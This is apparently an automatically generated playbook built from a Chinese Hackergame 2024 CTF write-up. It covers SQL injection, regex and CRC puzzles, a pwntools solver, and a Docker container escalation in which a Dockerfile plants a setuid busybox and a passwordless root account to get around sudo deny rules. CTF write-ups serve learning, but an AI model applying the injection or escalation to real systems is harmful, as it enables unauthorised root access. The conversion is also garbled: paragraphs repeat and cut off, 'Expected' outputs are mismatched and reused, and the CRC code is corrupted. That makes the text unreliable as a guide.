# Hackergame 2024 解题报告 by piscesciurus

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88F57D479946DB7F`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/piscesciurus/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/piscesciurus/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

几百年没见到这么经典的SQL注入了，在conversation_id参数填入'or not shown or'即可看到一条隐藏的聊天记录，末尾有flag。这样就得到了第二小题的flag。……啊？

## Concept

几百年没见到这么经典的SQL注入了，在conversation_id参数填入'or not shown or'即可看到一条隐藏的聊天记录，末尾有flag。这样就得到了第二小题的flag。……啊？

## Objective

Reproduce the documented solution for Hackergame 2024 解题报告 by piscesciurus and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 千里挑一
- Easy
- Medium
- 题目B和题目C

## Tools

netcat, python, pwntools, file, radare2, docker, pycryptodome

## Phases

### analysis: 千里挑一

第一小题名为“千里挑一”。注意到包括隐藏的聊天记录在内，共有一千条，故“千里挑一”表示其中有一条藏有flag。所以写个爬虫把文本全部捞下来，然后在里面找异常内容。 正则高手

```js
y=[]
for(const e of document.getElementsByTagName('li')){
  y.push(await(await fetch(e.lastChild.href)).text())
  await new Promise(r=>setTimeout(r,400))
}
```

### analysis: Easy

虽然听上去像判断素数的正则表达式1?|(11+?)\1+，但是本题其实更像用正则表达式验证YYYY-MM-DD格式的日期，包含年月日范围和闰年判定，其中涉及4的倍数判定。16的倍数原理与之相同。 因为10000是16的倍数，所以只要末四位是16的倍数，整个数字就是16的倍数。 在大范围内随机生成的整数可以说不可能有三位数，所以根本不用考虑短的特例。

```python
'(0|1|2|3|4|5|6|7|8|9)*(%s)'%'|'.join('%04d'%i for i in range(0,10000,16))
```

### analysis: Medium

将除以13产生的13种余数作为状态，读入位b产生状态转移，使余数 × 2 + b。 有限自动机和（不含后向引用等扩展的）正则表达式等价（Kleene定理）。传闻有库greenery可以完成转换，但我安装后发现这个功能好像被砍了，只好自学Kleene算法。 Kleene算法是动态规划，结构有点像Floyd算法。fi→j,k表示只途径状态[0,&nbsp;k)从状态i转移到状态j的字符串集合（以正则表达式表示）。 注意对k的循环指定了特别的顺序。这是因为虽然无论何种排列顺序都能生成正确的正则表达式，但是不同的顺序结果长度不同。如果是for k in range(13)，就会生成数万字符长的正则表达式，虽然仍在限制范围内，但是会导致判定卡死。这里采用的顺序是随便试出来的。 为了扩展，许多正则表达式库选择更慢的回溯匹配。利用自动机降低正则表达式匹配复杂度的例子有Go语言使用的RE2。但本题是Python，那叫一个慢，太长的表达式甚至能造成DoS。不优化一下的话，就慢到没法出结果了。

```python
import re
def optimize(r: str) -> str:
    r = r.replace("()*", "")
    # 我要在这里放个xkcd链接，熟悉的同学可能已经知道是哪个了
    # https://xkcd.com/1313/
    while (r2 := re.sub(r"\(([^|)]+)\)(?!\*)", r"\1", r)) != r:
        r = r2
    r = re.sub(r"\(\|?([0-9])\|?\)\*", r"\1*", r)
    return r

from copy import deepcopy
r = [[set[str]() for _ in range(13)] for _ in range(13)]
for i in range(13):
    r[i][i].add("")
    r[i][i * 2 % 13].add("0")
    r[i][(i * 2 + 1) % 13].add("1")
for k in 0, 1, 12, 2, 11, 3, 10, 4, 9, 5, 8, 6, 7:
    r2 = deepcopy(r)
    for i in range(13):
        for j in range(13):
            if r[i][k] and r[k][j]:
                r2[i][j].add("(%s)(%s)*(%s)"
                    % tuple("|".join(sorted(x)) for x in (r[i][k], r[k][k], r[k][j])))
    r = r2
print(optimize("|".join(r[0][0])))
```

### analysis: 题目B和题目C

C题和B题代码几乎一样，区别是二次函数的常数也被惜字如金了，不知大小写，这一行的搜索空间是232，要是本地能爆相信很多选手都想跟这题爆了。 实际上我最先注意到的是一个奇怪的事情：每行的散列会被保存到TXT文件名中，在校验时读取，是否有些多余？这固然是一种很新的哈希表，但这怎么看都有蹊跷。注意到6个字节经过Base85编码后会变成8个ASCII字符，而answer_c也符合这个格式。（Python的Base85和Ascii85不是同一种编码。）再注意到行散列匹配但内容不匹配时会输出不匹配的字符。也就是说，只要控制每行的散列值等于0xd0a7b1dbd371，就能从最后一位开始逐字符爆破出flag。 我估计这是C题的解法。这也印证了C题做出人数如此少的原因：标称math，解法却需要与服务器交互爆破。但是这种解法可行的前提是至少要知道CRC多项式，还要反向计算散列值。散列函数只是一个二次函数，或许有办法解开，但CRC多项式怎么逆向呢？ 我找到了Reverse-Engineering a CRC Algorithm一文。虽然没怎么搞明白原理，但文中只要将一些特定构造的二进制表示中只有一个1的数

Documented artifact:
FE FF FF FF FF FF 0A
FD FF FF FF FF FF 0A
FB FF FF FF FF FF 0A
F7 FF FF FF FF FF 0A
EF FF FF FF FF FF 0A
DF FF FF FF FF FF 0A
BF FF FF FF FF FF 0A
7F FF FF FF FF FF 0A

**Expected:** from itertools import pairwise, product
v = [  # 由上文Mathematica程序解出
    [0x881d6e7f4e07, 0xf9dabda57046],
    [0x103adcfe9c0f, 0x71bd4f26223e],
    [0x99ee342d6b3c, 0xe809f7f75311],
    [0x33dc685ad679, 0x4e1bc3c9e7d4],
    [0xa3d4cebebe7d, 0xde235d65ffd0],
    [0xbc46bacbffa1, 0xc5b17158beac],
    [0x096ab68cbf0a, 0x788d7597ff43],
    [0x3976c52510a9, 0x488166ffada4],
]
ps = None
for a, b in pairwise(v):
    p = {x ^ y >> 1 for x, y in product(a, b)}
    if 0x800000000000 in p: continue
    if ps is None: ps = p
    else: ps &= p
print(ps)
print(bin(next(iter(ps)) | 0x800000000000)[:1:-1].replace("0", "b").replace("1", "B"))

### analysis: 题目B和题目C (command 2)

C题和B题代码几乎一样，区别是二次函数的常数也被惜字如金了，不知大小写，这一行的搜索空间是232，要是本地能爆相信很多选手都想跟这题爆了。 实际上我最先注意到的是一个奇怪的事情：每行的散列会被保存到TXT文件名中，在校验时读取，是否有些多余？这固然是一种很新的哈希表，但这怎么看都有蹊跷。注意到6个字节经过Base85编码后会变成8个ASCII字符，而answer_c也符合这个格式。（Python的Base85和Ascii85不是同一种编码。）再注意到行散列匹配但内容不匹配时会输出不匹配的字符。也就是说，只要控制每行的散列值等于0xd0a7b1dbd371，就能从最后一位开始逐字符爆破出flag。 我估计这是C题的解法。这也印证了C题做出人数如此少的原因：标称math，解法却需要与服务器交互爆破。但是这种解法可行的前提是至少要知道CRC多项式，还要反向计算散列值。散列函数只是一个二次函数，或许有办法解开，但CRC多项式怎么逆向呢？ 我找到了Reverse-Engineering a CRC Algorithm一文。虽然没怎么搞明白原理，但文中只要将一些特定构造的二进制表示中只有一个1的数

Documented artifact:
ka = {16^^Cb4EcdfD0A9F, 16^^a9dec1C1b7A3, 16^^60c4B0aAB4Bf};
kb = {16^^dbeEaed4cF43, 16^^FDFECeBdeeD9, 16^^B7E85A4E5Dcd};
kc = {16^^DFFFFFFFFFFF, 16^^FFFFFFFFFFFF, 16^^FFFFFFFFFFFF};
le[str_] := FromDigits[StringJoin[Reverse[StringJoin
  /@ Partition[Characters[str], 2]]], 16]; (* 小端序十六进制字符串转整数 *)
BaseForm[Table[x /. Solve[kb . {x^2, x, 1} == le[y], x, Modulus -> 2^48],
  {y, {"8f7b6442dfb0", "679ad0e1f734", "d9219a401755", "3123377f43a0",
       "1df0b0aeb72c", "4984e5405fe8", "735309bf06ce", "016dd81dc2c0"}}], 16]

**Expected:** from itertools import pairwise, product
v = [  # 由上文Mathematica程序解出
    [0x881d6e7f4e07, 0xf9dabda57046],
    [0x103adcfe9c0f, 0x71bd4f26223e],
    [0x99ee342d6b3c, 0xe809f7f75311],
    [0x33dc685ad679, 0x4e1bc3c9e7d4],
    [0xa3d4cebebe7d, 0xde235d65ffd0],
    [0xbc46bacbffa1, 0xc5b17158beac],
    [0x096ab68cbf0a, 0x788d7597ff43],
    [0x3976c52510a9, 0x488166ffada4],
]
ps = None
for a, b in pairwise(v):
    p = {x ^ y >> 1 for x, y in product(a, b)}
    if 0x800000000000 in p: continue
    if ps is None: ps = p
    else: ps &= p
print(ps)
print(bin(next(iter(ps)) | 0x800000000000)[:1:-1].replace("0", "b").replace("1", "B"))

### analysis: 题目B和题目C (command 3)

C题和B题代码几乎一样，区别是二次函数的常数也被惜字如金了，不知大小写，这一行的搜索空间是232，要是本地能爆相信很多选手都想跟这题爆了。 实际上我最先注意到的是一个奇怪的事情：每行的散列会被保存到TXT文件名中，在校验时读取，是否有些多余？这固然是一种很新的哈希表，但这怎么看都有蹊跷。注意到6个字节经过Base85编码后会变成8个ASCII字符，而answer_c也符合这个格式。（Python的Base85和Ascii85不是同一种编码。）再注意到行散列匹配但内容不匹配时会输出不匹配的字符。也就是说，只要控制每行的散列值等于0xd0a7b1dbd371，就能从最后一位开始逐字符爆破出flag。 我估计这是C题的解法。这也印证了C题做出人数如此少的原因：标称math，解法却需要与服务器交互爆破。但是这种解法可行的前提是至少要知道CRC多项式，还要反向计算散列值。散列函数只是一个二次函数，或许有办法解开，但CRC多项式怎么逆向呢？ 我找到了Reverse-Engineering a CRC Algorithm一文。虽然没怎么搞明白原理，但文中只要将一些特定构造的二进制表示中只有一个1的数

```python
poly, poly_degree = 'CcccCCcCcccCCCCcCCccCCccccCccCcCCCcCCCCCCCccCCCCC', 48
flip = sum(['c', 'C'].index(poly[i + 1])  bytes:
    digest ^= (1 > poly_degree - 1 & 1
        digest ^= flip * do
        digest <<= 1
        digest |= do
    digest ^= (1 << poly_degree) - 1
    digest &= (1 << poly_degree) - 1
    return digest.to_bytes(6, "little")
```

**Expected:** from itertools import pairwise, product
v = [  # 由上文Mathematica程序解出
    [0x881d6e7f4e07, 0xf9dabda57046],
    [0x103adcfe9c0f, 0x71bd4f26223e],
    [0x99ee342d6b3c, 0xe809f7f75311],
    [0x33dc685ad679, 0x4e1bc3c9e7d4],
    [0xa3d4cebebe7d, 0xde235d65ffd0],
    [0xbc46bacbffa1, 0xc5b17158beac],
    [0x096ab68cbf0a, 0x788d7597ff43],
    [0x3976c52510a9, 0x488166ffada4],
]
ps = None
for a, b in pairwise(v):
    p = {x ^ y >> 1 for x, y in product(a, b)}
    if 0x800000000000 in p: continue
    if ps is None: ps = p
    else: ps &= p
print(ps)
print(bin(next(iter(ps)) | 0x800000000000)[:1:-1].replace("0", "b").replace("1", "B"))

### analysis: Hard

直接使用上述积分并提升幂次的话，会导致SymPy卡死。 SymPy计算积分很快，但是不知道为什么加上一个常数项就会变慢。最重要的是，判定区间上函数值正变得很慢。这样的函数在面对十几位的输入时就卡死了，还是需要注意力。 注意到前述视频中提到的@泰勒猫爱丽丝的另一个视频《知乎大佬是怎么“注意到”这么恐怖的积分的？》详细介绍了系数导出方法，搜索integral approximation to pi也能找到一篇介绍了同样方法的文章Integral approximations to π with nonnegative integrands。因为不需要最简，所以选取能覆盖最后一问精度的幂次，事先算出积分值表达式，编程实现待定系数法求解部分即可。通过注意力得到的积分计算和判定都很快。 远程主机强迫关闭了一个现有的连接 装虚拟机，增强功能装不上；连远程服务器，文件传不过去。剪贴板还是坏的，见怪不怪了。 模拟键盘上传脚本，手动截图下载数据。这哪是CTF，这是早期草台班子驯服野生RDP实录。 虽然远程主机上有Python，但是没网，装不了库，用处有限，其实这种时候浏览器更好用。 VNC画质拉到最高，

Documented artifact:
#^v:: {
	SendText A_Clipboard
}

**Expected:** (x*x-x)**64/2**30/(x*x+1)+2199496269931868203800149756151730543362676840844586435379483/700121407343685092214243286289756273641462048387187186073600-C
...
from pwn import *
from fractions import Fraction

conn = remote("{target_ip}", 14514)
conn.sendafter(b"token:", b"114514:asdfgh==\n")
context.log_level = "debug"

m = [
    [-4398046511104, 4398046511104],
    [
        Fraction(
            230405289661242341905876147729168724781105527869565961770111357024234992063310792221807,
            16675649369111254460023254704624715250723149010446973690900864567369971000,
        ),
        Fraction(
            -194161760950485119583603495277389374815538366182218507109644401986701079185812018101,
            14052513513296000949457798908391613975328496357118236256377133062390425,
        ),
    ],
]  # ∫ = m @ [π, 1]
d = m[0][0] * m[1][1] - m[0][1] * m[1][0]

for _ in range(40):
    conn.recvuntil(b">=")
    a = Fraction(conn.recvuntil(b"\n").decode())
    b = (m[0][1] * a + m[1][1]) / d
    c = (-m[0][0] * a - m[1][0]) / d
    conn.sendafter(b": ", f"(x*(1-x))**88*({b}*x*x+{c})/(x*x+1)\n".encode())
conn.recvall()

### analysis: Hard (command 2)

直接使用上述积分并提升幂次的话，会导致SymPy卡死。 SymPy计算积分很快，但是不知道为什么加上一个常数项就会变慢。最重要的是，判定区间上函数值正变得很慢。这样的函数在面对十几位的输入时就卡死了，还是需要注意力。 注意到前述视频中提到的@泰勒猫爱丽丝的另一个视频《知乎大佬是怎么“注意到”这么恐怖的积分的？》详细介绍了系数导出方法，搜索integral approximation to pi也能找到一篇介绍了同样方法的文章Integral approximations to π with nonnegative integrands。因为不需要最简，所以选取能覆盖最后一问精度的幂次，事先算出积分值表达式，编程实现待定系数法求解部分即可。通过注意力得到的积分计算和判定都很快。 远程主机强迫关闭了一个现有的连接 装虚拟机，增强功能装不上；连远程服务器，文件传不过去。剪贴板还是坏的，见怪不怪了。 模拟键盘上传脚本，手动截图下载数据。这哪是CTF，这是早期草台班子驯服野生RDP实录。 虽然远程主机上有Python，但是没网，装不了库，用处有限，其实这种时候浏览器更好用。 VNC画质拉到最高，

Documented artifact:

fi.oninput=async()=>{
f=new Uint8Array(await fi.files[0].arrayBuffer())
im=new ImageData(hi.width,hi.height)
for(i=0;i

**Expected:** (x*x-x)**64/2**30/(x*x+1)+2199496269931868203800149756151730543362676840844586435379483/700121407343685092214243286289756273641462048387187186073600-C
...
from pwn import *
from fractions import Fraction

conn = remote("{target_ip}", 14514)
conn.sendafter(b"token:", b"114514:asdfgh==\n")
context.log_level = "debug"

m = [
    [-4398046511104, 4398046511104],
    [
        Fraction(
            230405289661242341905876147729168724781105527869565961770111357024234992063310792221807,
            16675649369111254460023254704624715250723149010446973690900864567369971000,
        ),
        Fraction(
            -194161760950485119583603495277389374815538366182218507109644401986701079185812018101,
            14052513513296000949457798908391613975328496357118236256377133062390425,
        ),
    ],
]  # ∫ = m @ [π, 1]
d = m[0][0] * m[1][1] - m[0][1] * m[1][0]

for _ in range(40):
    conn.recvuntil(b">=")
    a = Fraction(conn.recvuntil(b"\n").decode())
    b = (m[0][1] * a + m[1][1]) / d
    c = (-m[0][0] * a - m[1][0]) / d
    conn.sendafter(b": ", f"(x*(1-x))**88*({b}*x*x+{c})/(x*x+1)\n".encode())
conn.recvall()

### privilege_escalation: No Enough Privilege

无需密码的可提权命令列表： 去年的Docker题指出，挂载卷对应的外部root用户和容器里面的root ID一致，所以能拿到容器里面的root就可以得到外部的仅root可读的文件。今年只能以普通用户的身份进入容器，要想办法在容器里提权到root。 因为容器镜像内容完全可控，所以在镜像里塞个root所有的setuid程序就能提权了。 因为只有终端，文件上传很慢，再加上连不上Docker Hub等各种因素，所以从零开始构造镜像吧！busybox是个很不错的选择，官方提供的2MB静态链接二进制里包含了各种实用命令行工具，将它设置为setuid就能以root身份做这样那样的事情。 构建出来的镜像压缩后只有684KB。看到群友接连吐槽ZMODEM，我果断选择最朴实无华的网页终端粘贴一万行Base64上传法，少走不知道多少弯路。不用gzip而用xz的话能压得更小，但服务器上没有xz，解压不了。

```bash
/usr/bin/docker run --rm -u 1000:1000 *
/usr/bin/docker image load
!/usr/bin/docker * -u0*
!/usr/bin/docker * -u?0*
!/usr/bin/docker * --user?0*
!/usr/bin/docker * -ur*
!/usr/bin/docker * -u?r*
!/usr/bin/docker * --user?r*
```

### privilege_escalation: No Enough Privilege (command 2)

无需密码的可提权命令列表： 去年的Docker题指出，挂载卷对应的外部root用户和容器里面的root ID一致，所以能拿到容器里面的root就可以得到外部的仅root可读的文件。今年只能以普通用户的身份进入容器，要想办法在容器里提权到root。 因为容器镜像内容完全可控，所以在镜像里塞个root所有的setuid程序就能提权了。 因为只有终端，文件上传很慢，再加上连不上Docker Hub等各种因素，所以从零开始构造镜像吧！busybox是个很不错的选择，官方提供的2MB静态链接二进制里包含了各种实用命令行工具，将它设置为setuid就能以root身份做这样那样的事情。 构建出来的镜像压缩后只有684KB。看到群友接连吐槽ZMODEM，我果断选择最朴实无华的网页终端粘贴一万行Base64上传法，少走不知道多少弯路。不用gzip而用xz的话能压得更小，但服务器上没有xz，解压不了。

Documented artifact:
FROM scratch AS builder
COPY busybox /busybox
COPY busybox /bin/sh
RUN /busybox chmod 6777 /busybox; echo 'root::0:0::/root:/bin/sh' > /passwd

FROM scratch
COPY --from=builder /busybox /bin/busybox
COPY --from=builder /passwd /etc/passwd
RUN ["/bin/busybox", "ln", "-s", "/bin/busybox", "/bin/sh"]
CMD ["/bin/sh"]

### privilege_escalation: No Enough Privilege (command 3)

无需密码的可提权命令列表： 去年的Docker题指出，挂载卷对应的外部root用户和容器里面的root ID一致，所以能拿到容器里面的root就可以得到外部的仅root可读的文件。今年只能以普通用户的身份进入容器，要想办法在容器里提权到root。 因为容器镜像内容完全可控，所以在镜像里塞个root所有的setuid程序就能提权了。 因为只有终端，文件上传很慢，再加上连不上Docker Hub等各种因素，所以从零开始构造镜像吧！busybox是个很不错的选择，官方提供的2MB静态链接二进制里包含了各种实用命令行工具，将它设置为setuid就能以root身份做这样那样的事情。 构建出来的镜像压缩后只有684KB。看到群友接连吐槽ZMODEM，我果断选择最朴实无华的网页终端粘贴一万行Base64上传法，少走不知道多少弯路。不用gzip而用xz的话能压得更小，但服务器上没有xz，解压不了。

```bash
# 本地构建镜像
docker build -t a .
docker image save a | gzip -9 | base64 > a.txt
docker image rm a
```

### analysis: Unbreakable!

security-opt=no-new-privileges会导致容器内setuid失败，也就用不了su。但是，并没有说不能再次指定security-opt参数，用后面的参数覆盖前面的，就又能套用上一小题的做法了。 我确信，天空将你我相连

```bash
/usr/bin/docker run --rm --security-opt=no-new-privileges -u 1000:1000 *
/usr/bin/docker image load
!/usr/bin/docker * -u0*
!/usr/bin/docker * -u?0*
!/usr/bin/docker * --user?0*
!/usr/bin/docker * -ur*
!/usr/bin/docker * -u?r*
!/usr/bin/docker * --user?r*
!/usr/bin/docker * --privileged*
!/usr/bin/docker * --device*
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/piscesciurus/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/piscesciurus/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
